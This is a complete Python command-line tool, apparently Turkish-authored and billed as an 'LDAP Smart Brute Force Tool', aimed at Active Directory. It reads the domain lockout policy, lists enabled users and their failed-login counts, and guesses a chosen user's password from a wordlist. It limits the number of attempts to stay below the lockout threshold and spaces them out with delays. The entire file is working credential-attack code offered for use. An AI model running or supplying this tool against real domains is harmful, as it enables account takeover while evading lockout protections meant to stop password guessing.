#!/usr/bin/env python3

from ldap3 import Server, Connection, ALL, NTLM, SUBTREE
from ldap3.core.exceptions import LDAPException
import sys
import time
from datetime import datetime, timedelta
import argparse

class LDAPPolicyAnalyzer:
    def __init__(self, dc_ip, domain, username, password, use_ssl=False):
        self.dc_ip = dc_ip
        self.domain = domain
        self.username = username
        self.password = password
        self.use_ssl = use_ssl
        self.port = 636 if use_ssl else 389
        self.base_dn = self._domain_to_dn(domain)
        self.domain_policy = {}
        self.connection = None
        
    def _domain_to_dn(self, domain):
        parts = domain.split('.')
        return ','.join([f'DC={part}' for part in parts])
    
    def connect(self):
        try:
            print(f"[*] LDAP bağlantısı kuruluyor...")
            print(f"    DC: {self.dc_ip}:{self.port}")
            print(f"    Domain: {self.domain}")
            print(f"    User: {self.username}")
            print(f"    SSL: {self.use_ssl}")
            
            server = Server(self.dc_ip, port=self.port, get_info=ALL, use_ssl=self.use_ssl)
            user_dn = f"{self.domain}\\{self.username}"
            self.connection = Connection(
                server,
                user=user_dn,
                password=self.password,
                authentication=NTLM,
                auto_bind=True
            )
            
            print(f"[+] LDAP bağlantısı başarılı!")
            print(f"[+] Server: {self.connection.server.info.other['dnsHostName']}")
            print(f"[+] Domain Controller: {self.connection.server.info.other['ldapServiceName']}")
            
            return True
            
        except LDAPException as e:
            print(f"[-] LDAP bağlantı hatası: {e}")
            return False
        except Exception as e:
            print(f"[-] Hata: {e}")
            return False
    
    def get_domain_password_policy(self):
        try:
            print(f"\n[*] Domain Password Policy çekiliyor...")
            print("=" * 70)
            
            policy_dn = self.base_dn
            attributes = [
                'maxPwdAge',
                'minPwdAge',
                'minPwdLength',
                'pwdHistoryLength',
                'pwdProperties',
                'lockoutThreshold',
                'lockoutDuration',
                'lockOutObservationWindow',
            ]
            
            self.connection.search(
                search_base=policy_dn,
                search_filter='(objectClass=domain)',
                search_scope=SUBTREE,
                attributes=attributes
            )
            
            if self.connection.entries:
                entry = self.connection.entries[0]
                
                lockout_threshold = int(entry.lockoutThreshold.value) if entry.lockoutThreshold else 0
                
                if entry.lockoutDuration:
                    if isinstance(entry.lockoutDuration.value, int):
                        lockout_duration = abs(int(entry.lockoutDuration.value))
                        lockout_duration_minutes = (lockout_duration / 600000000) if lockout_duration > 0 else 0
                    else:
                        lockout_duration_minutes = abs(entry.lockoutDuration.value.total_seconds() / 60)
                else:
                    lockout_duration_minutes = 0
                
                if entry.lockOutObservationWindow:
                    if isinstance(entry.lockOutObservationWindow.value, int):
                        observation_window = abs(int(entry.lockOutObservationWindow.value))
                        observation_window_minutes = (observation_window / 600000000) if observation_window > 0 else 0
                    else:
                        observation_window_minutes = abs(entry.lockOutObservationWindow.value.total_seconds() / 60)
                else:
                    observation_window_minutes = 0
                
                min_pwd_length = int(entry.minPwdLength.value) if entry.minPwdLength else 0
                pwd_history = int(entry.pwdHistoryLength.value) if entry.pwdHistoryLength else 0
                
                self.domain_policy = {
                    'lockoutThreshold': lockout_threshold,
                    'lockoutDuration_minutes': lockout_duration_minutes,
                    'observationWindow_minutes': observation_window_minutes,
                    'minPwdLength': min_pwd_length,
                    'pwdHistoryLength': pwd_history
                }
                
                print(f"\n[+] Domain Password Policy:")
                print(f"    {'─' * 60}")
                print(f"    🔐 Lockout Threshold: {lockout_threshold}")
                if lockout_threshold == 0:
                    print(f"       ⚠️  Account lockout KAPALI!")
                else:
                    print(f"       ℹ️  {lockout_threshold} başarısız denemeden sonra kilitlenir")
                
                print(f"\n    ⏱️  Lockout Duration: {lockout_duration_minutes:.0f} dakika")
                print(f"    🔄 Observation Window: {observation_window_minutes:.0f} dakika")
                print(f"    📏 Minimum Password Length: {min_pwd_length}")
                print(f"    📜 Password History: {pwd_history}")
                print(f"    {'─' * 60}")
                
                return self.domain_policy
                
            else:
                print(f"[-] Domain policy bulunamadı")
                return None
                
        except Exception as e:
            print(f"[-] Hata: {e}")
            return None
    
    def get_user_lockout_status(self, target_username):
        try:
            print(f"\n[*] Kullanıcı durumu kontrol ediliyor: {target_username}")
            print("=" * 70)
            
            search_filter = f"(sAMAccountName={target_username})"
            attributes = [
                'sAMAccountName',
                'distinguishedName',
                'userAccountControl',
                'lockoutTime',
                'badPwdCount',
                'badPasswordTime',
                'pwdLastSet',
                'lastLogon',
                'accountExpires'
            ]
            
            self.connection.search(
                search_base=self.base_dn,
                search_filter=search_filter,
                search_scope=SUBTREE,
                attributes=attributes
            )
            
            if self.connection.entries:
                entry = self.connection.entries[0]
                
                uac = int(entry.userAccountControl.value)
                is_disabled = bool(uac & 0x0002)
                is_locked = bool(uac & 0x0010)
                password_not_required = bool(uac & 0x0020)
                dont_expire_password = bool(uac & 0x10000)
                
                bad_pwd_count = int(entry.badPwdCount.value) if entry.badPwdCount else 0
                lockout_time = int(entry.lockoutTime.value) if entry.lockoutTime else 0
                bad_pwd_time = entry.badPasswordTime.value if entry.badPasswordTime else None
                
                print(f"\n[+] Kullanıcı Bilgileri:")
                print(f"    {'─' * 60}")
                print(f"    👤 Username: {entry.sAMAccountName.value}")
                print(f"    📍 DN: {entry.distinguishedName.value}")
                
                print(f"\n    📊 Hesap Durumu:")
                print(f"       • Devre Dışı: {'🔴 EVET' if is_disabled else '🟢 HAYIR'}")
                print(f"       • Kilitli: {'🔴 EVET' if (is_locked or lockout_time > 0) else '🟢 HAYIR'}")
                
                print(f"\n    🔑 Şifre Denemeleri:")
                print(f"       • Başarısız Deneme Sayısı: {bad_pwd_count}")
                
                if self.domain_policy and self.domain_policy.get('lockoutThreshold', 0) > 0:
                    remaining = self.domain_policy['lockoutThreshold'] - bad_pwd_count
                    print(f"       • KALAN DENEME HAKKI: {remaining}")
                    
                    if remaining <= 1:
                        print(f"       ⚠️  DİKKAT! Sadece {remaining} deneme hakkı kaldı!")
                
                if bad_pwd_time:
                    print(f"       • Son Başarısız Deneme: {bad_pwd_time}")
                
                print(f"    {'─' * 60}")
                
                user_info = {
                    'username': entry.sAMAccountName.value,
                    'is_disabled': is_disabled,
                    'is_locked': is_locked or lockout_time > 0,
                    'bad_pwd_count': bad_pwd_count,
                    'lockout_time': lockout_time,
                    'password_not_required': password_not_required
                }
                
                return user_info
                
            else:
                print(f"[-] Kullanıcı bulunamadı: {target_username}")
                return None
                
        except Exception as e:
            print(f"[-] Hata: {e}")
            return None
    
    def enumerate_users(self, filter_enabled=True, filter_not_locked=True):
        try:
            print(f"\n[*] Domain kullanıcıları listeleniyor...")
            print("=" * 70)
            
            filters = ["(objectClass=user)", "(objectCategory=person)"]
            if filter_enabled:
                filters.append("(!(userAccountControl:1.2.840.113556.1.4.803:=2))")
            if filter_not_locked:
                filters.append("(!(userAccountControl:1.2.840.113556.1.4.803:=16))")
            
            search_filter = f"(&{''.join(filters)})"
            attributes = ['sAMAccountName', 'description', 'badPwdCount']
            
            self.connection.search(
                search_base=self.base_dn,
                search_filter=search_filter,
                search_scope=SUBTREE,
                attributes=attributes,
                paged_size=100
            )
            
            users = []
            print(f"\n[+] Bulunan Kullanıcılar:")
            print(f"    {'Username':<30} {'Bad Pwd Count':<15} {'Description':<30}")
            print(f"    {'-' * 75}")
            
            for entry in self.connection.entries:
                username = entry.sAMAccountName.value
                desc = entry.description.value if entry.description else ""
                bad_count = int(entry.badPwdCount.value) if entry.badPwdCount else 0
                
                users.append({
                    'username': username,
                    'description': desc,
                    'bad_pwd_count': bad_count
                })
                
                print(f"    {username:<30} {bad_count:<15} {str(desc)[:30]:<30}")
            
            print(f"\n[+] Toplam {len(users)} kullanıcı bulundu")
            
            return users
            
        except Exception as e:
            print(f"[-] Hata: {e}")
            return []
    
    def test_credential(self, test_username, test_password):
        try:
            server = Server(self.dc_ip, port=self.port, get_info=ALL, use_ssl=self.use_ssl)
            user_dn = f"{self.domain}\\{test_username}"
            
            test_conn = Connection(
                server,
                user=user_dn,
                password=test_password,
                authentication=NTLM,
                auto_bind=False
            )
            
            if test_conn.bind():
                test_conn.unbind()
                return True
            else:
                return False
                
        except Exception as e:
            return False
    
    def smart_brute_force(self, target_username, password_list, safe_mode=True, delay=5):
        print(f"\n[*] Smart Brute Force Başlatılıyor...")
        print("=" * 70)
        
        if not self.domain_policy:
            print(f"[-] Domain policy henüz çekilmedi!")
            return None
        
        user_info = self.get_user_lockout_status(target_username)
        
        if not user_info:
            print(f"[-] Kullanıcı bilgileri alınamadı")
            return None
        
        if user_info['is_disabled']:
            print(f"[-] Kullanıcı devre dışı!")
            return None
        
        if user_info['is_locked']:
            print(f"[-] Kullanıcı kilitli!")
            return None
        
        lockout_threshold = self.domain_policy.get('lockoutThreshold', 0)
        current_bad_count = user_info['bad_pwd_count']
        
        if lockout_threshold == 0:
            max_attempts = len(password_list)
            print(f"\n[!] Lockout kapalı, tüm şifreleri deneyebiliriz ({max_attempts})")
        else:
            if safe_mode:
                max_attempts = max(0, lockout_threshold - current_bad_count - 1)
            else:
                max_attempts = max(0, lockout_threshold - current_bad_count)
            
            print(f"\n[!] Güvenli Deneme Ayarları:")
            print(f"    • Lockout Threshold: {lockout_threshold}")
            print(f"    • Mevcut Bad Count: {current_bad_count}")
            print(f"    • Safe Mode: {safe_mode}")
            print(f"    • Bu oturumda yapılacak MAX deneme: {max_attempts}")
        
        if max_attempts == 0:
            print(f"\n[-] Güvenli deneme hakkı kalmadı!")
            print(f"[!] Observation window geçtikten sonra tekrar dene")
            return None
        
        passwords_to_try = password_list[:max_attempts]
        
        print(f"\n[*] {len(passwords_to_try)} şifre denenecek")
        print(f"[*] Denemeler arası bekleme: {delay} saniye")
        print(f"[*] Başlangıç: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
        print("=" * 70)
        
        found_password = None
        
        for i, password in enumerate(passwords_to_try, 1):
            print(f"\n[Deneme {i}/{len(passwords_to_try)}] Testing: {password[:20]}{'...' if len(password) > 20 else ''}")
            
            result = self.test_credential(target_username, password)
            
            if result:
                print(f"\n{'=' * 70}")
                print(f"[+] ✓ ŞİFRE BULUNDU!")
                print(f"[+] Kullanıcı: {target_username}")
                print(f"[+] Şifre: {password}")
                print(f"{'=' * 70}")
                found_password = password
                break
            else:
                print(f"[-] ✗ Başarısız")
            
            if i < len(passwords_to_try):
                print(f"[*] {delay} saniye bekleniyor...")
                time.sleep(delay)
            
            if i % 3 == 0 and i < len(passwords_to_try):
                print(f"\n[*] Ara durum kontrolü...")
                self.get_user_lockout_status(target_username)
        
        print(f"\n{'=' * 70}")
        print(f"[*] Brute Force Tamamlandı")
        print(f"[*] Toplam Deneme: {i}/{len(passwords_to_try)}")
        print(f"[*] Bitiş: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
        
        if found_password:
            print(f"[+] Durum: ✓ BAŞARILI")
        else:
            print(f"[-] Durum: ✗ BAŞARISIZ")
        
        print(f"{'=' * 70}")
        
        print(f"\n[*] Son durum kontrolü...")
        self.get_user_lockout_status(target_username)
        
        return found_password
    
    def disconnect(self):
        if self.connection:
            self.connection.unbind()
            print(f"\n[*] LDAP bağlantısı kapatıldı")


def main():
    parser = argparse.ArgumentParser(
        description='LDAP Smart Brute Force Tool',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python3 ldap_brute.py -d 192.168.1.10 -D CORP.LOCAL -u admin -p Pass123 --get-policy
  python3 ldap_brute.py -d 192.168.1.10 -D CORP.LOCAL -u admin -p Pass123 --check-user john.doe
  python3 ldap_brute.py -d 192.168.1.10 -D CORP.LOCAL -u admin -p Pass123 --enum-users
  python3 ldap_brute.py -d 192.168.1.10 -D CORP.LOCAL -u admin -p Pass123 --brute-force john.doe --wordlist pass.txt --safe-mode
        """
    )
    
    parser.add_argument('-d', '--dc-ip', required=True, help='Domain Controller IP')
    parser.add_argument('-D', '--domain', required=True, help='Domain name (e.g., CORP.LOCAL)')
    parser.add_argument('-u', '--username', required=True, help='Valid username')
    parser.add_argument('-p', '--password', required=True, help='Valid password')
    parser.add_argument('--ssl', action='store_true', help='Use LDAPS (port 636)')
    
    parser.add_argument('--get-policy', action='store_true', help='Show domain password policy')
    parser.add_argument('--check-user', metavar='USERNAME', help='Check user lockout status')
    parser.add_argument('--enum-users', action='store_true', help='Enumerate domain users')
    
    parser.add_argument('--brute-force', metavar='TARGET_USER', help='Target user for brute force')
    parser.add_argument('--wordlist', metavar='FILE', help='Password wordlist file')
    parser.add_argument('--safe-mode', action='store_true', help='Safe mode (stop before lockout)')
    parser.add_argument('--delay', type=int, default=5, help='Delay between attempts (default: 5)')
    
    args = parser.parse_args()
    
    analyzer = LDAPPolicyAnalyzer(
        dc_ip=args.dc_ip,
        domain=args.domain,
        username=args.username,
        password=args.password,
        use_ssl=args.ssl
    )
    
    if not analyzer.connect():
        sys.exit(1)
    
    try:
        analyzer.get_domain_password_policy()
        
        if args.get_policy:
            pass
        
        if args.check_user:
            analyzer.get_user_lockout_status(args.check_user)
        
        if args.enum_users:
            analyzer.enumerate_users()
        
        if args.brute_force:
            if not args.wordlist:
                print(f"[-] Brute force için --wordlist gerekli!")
                sys.exit(1)
            
            try:
                with open(args.wordlist, 'r', encoding='utf-8', errors='ignore') as f:
                    passwords = [line.strip() for line in f if line.strip()]
                
                print(f"\n[+] {len(passwords)} şifre yüklendi: {args.wordlist}")
                
                analyzer.smart_brute_force(
                    target_username=args.brute_force,
                    password_list=passwords,
                    safe_mode=args.safe_mode,
                    delay=args.delay
                )
                
            except FileNotFoundError:
                print(f"[-] Şifre dosyası bulunamadı: {args.wordlist}")
                sys.exit(1)
    
    finally:
        analyzer.disconnect()


if __name__ == '__main__':
    main()
